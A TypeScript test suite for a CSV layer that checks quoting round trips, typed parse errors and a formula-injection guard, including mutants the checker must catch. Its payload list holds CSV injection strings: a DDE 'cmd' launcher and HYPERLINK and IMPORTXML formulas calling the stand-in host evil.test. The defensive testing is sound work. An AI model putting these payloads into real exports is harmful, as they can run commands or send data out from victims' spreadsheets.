// CSV layer: RFC 4180 round trip over hostile text, and the formula-injection guard with a mutant that the checker must catch. Synthetic data only.
import { test } from "node:test";
import assert from "node:assert/strict";
import { toCsv, parseCsv, neutraliseCell, unguardCell, CsvError, csvLine } from "../src/dataio/csv.ts";

// The known payload set (OWASP CSV injection list plus spreadsheet-specific leads).
const PAYLOADS = [
  "=1+1", "=cmd|' /C calc'!A0", '=HYPERLINK("http://evil.test","x")', "+1+1", "-2+3", "@SUM(1,1)", "\t=1+1", "\r=1+1", "=IMPORTXML(\"http://evil.test\",\"//a\")",
  "  =1+1", " =1+1", "\u0001=1+1", "-1", "+", "@", "=",
];
// What every injection-safe serialiser must satisfy: no cell, after parsing the output back, may start with a formula lead.
function safe(serialise: (cols: string[], rows: Record<string, string>[]) => string): boolean {
  const out = parseCsv(serialise(["a"], PAYLOADS.map((a) => ({ a }))));
  return out.slice(1).every((r) => !/^[=+\-@\t\r]/.test(r[0]) && !/^[\s\u0000-\u001f ]+[=+\-@]/.test(r[0]));
}
test("csv: every payload in the known set is neutralised", () => {
  assert.ok(safe((c, r) => toCsv(c, r)));
  for (const p of PAYLOADS) assert.ok(neutraliseCell(p).startsWith("'"), JSON.stringify(p));
});
test("csv mutation: serialisers without the guard, or with a partial guard, are caught by the same check", () => {
  const q = (v: string) => '"' + v.replace(/"/g, '""') + '"';
  const make = (guard: (v: string) => string) => (c: string[], r: Record<string, string>[]) => c.join(",") + "\r\n" + r.map((x) => q(guard(x.a))).join("\r\n") + "\r\n";
  assert.equal(safe(make((v) => v)), false, "no guard");
  assert.equal(safe(make((v) => (v.startsWith("=") ? "'" + v : v))), false, "only =");
  assert.equal(safe(make((v) => (/^[=+\-@]/.test(v) ? "'" + v : v))), false, "skips tab and CR");
  assert.equal(safe(make((v) => (/^[=+\-@\t\r]/.test(v) ? "'" + v : v))), false, "skips leading spaces and control characters");
  assert.equal(safe(make(neutraliseCell)), true, "the real guard passes the same check");
});
test("csv: numbers and booleans are never prefixed, text that merely contains a lead is left alone", () => {
  assert.equal(csvLine([-5, true, false, null, undefined, "a=b", "x-y", "1-2"]), "-5,true,false,,,a=b,x-y,1-2\r\n");
});
test("csv: unguard reverses exactly one apostrophe in front of a formula lead", () => {
  assert.equal(unguardCell("'=1+1"), "=1+1");
  assert.equal(unguardCell("'hello"), "'hello");
  assert.equal(unguardCell("''=1"), "''=1");
});
test("csv: quoting, doubled quotes, embedded newlines, BOM, CRLF and lone CR parse back exactly", () => {
  const rows = [["a", 'he said "hi", ok', "line1\nline2", " padded ", ""], ["x", "y\r\nz", "é漢字😀", "'", "=ok"]];
  const csv = toCsv(["c1", "c2", "c3", "c4", "c5"], rows.map((r) => Object.fromEntries(r.map((v, i) => [`c${i + 1}`, v]))), { bom: true });
  assert.equal(csv.charCodeAt(0), 0xfeff);
  const back = parseCsv(csv);
  assert.deepEqual(back[0], ["c1", "c2", "c3", "c4", "c5"]);
  assert.deepEqual(back[1], ["a", 'he said "hi", ok', "line1\nline2", " padded ", ""]);
  assert.deepEqual(back[2].slice(0, 4), ["x", "y\r\nz", "é漢字😀", "'"]);
  assert.equal(back[2][4], "'=ok", "the guard is visible in the file");
  assert.deepEqual(parseCsv("a,b\rc,d\n\ne,f\r\n"), [["a", "b"], ["c", "d"], ["e", "f"]]);
});
test("csv: unterminated quote and cell bomb are refused with a typed error", () => {
  assert.throws(() => parseCsv('a,"b'), (e: unknown) => e instanceof CsvError && e.code === "unterminated_quote");
  assert.throws(() => parseCsv("a,b,c\n1,2,3\n", { maxCells: 4 }), (e: unknown) => e instanceof CsvError && e.code === "too_many_cells");
});
test("csv property: random unicode tables with commas, quotes and newlines survive write then read (leading formula leads gain exactly one apostrophe)", () => {
  let seed = 12345; const rnd = () => (seed = (seed * 1103515245 + 12345) & 0x7fffffff) / 0x7fffffff;
  const alphabet = ['a', 'Z', '0', ',', '"', '\n', '\r', ' ', '=', '+', '-', '@', '\t', 'é', '漢', '😀', "'", ';'];
  for (let t = 0; t < 300; t++) {
    const ncol = 1 + Math.floor(rnd() * 5), nrow = 1 + Math.floor(rnd() * 6);
    const cols = Array.from({ length: ncol }, (_, i) => `c${i}`);
    const rows = Array.from({ length: nrow }, () => Object.fromEntries(cols.map((c) => [c, Array.from({ length: Math.floor(rnd() * 8) }, () => alphabet[Math.floor(rnd() * alphabet.length)]).join("")])));
    const back = parseCsv(toCsv(cols, rows));
    const expectRows = rows.filter((r) => !(cols.length === 1 && r.c0 === ""));   // a lone empty cell is a blank line, which the parser skips by design
    assert.equal(back.length - 1, expectRows.length, JSON.stringify(rows));
    expectRows.forEach((r, i) => cols.forEach((c, j) => assert.equal(back[i + 1][j], neutraliseCell(r[c]), `${JSON.stringify(r[c])}`)));
  }
});
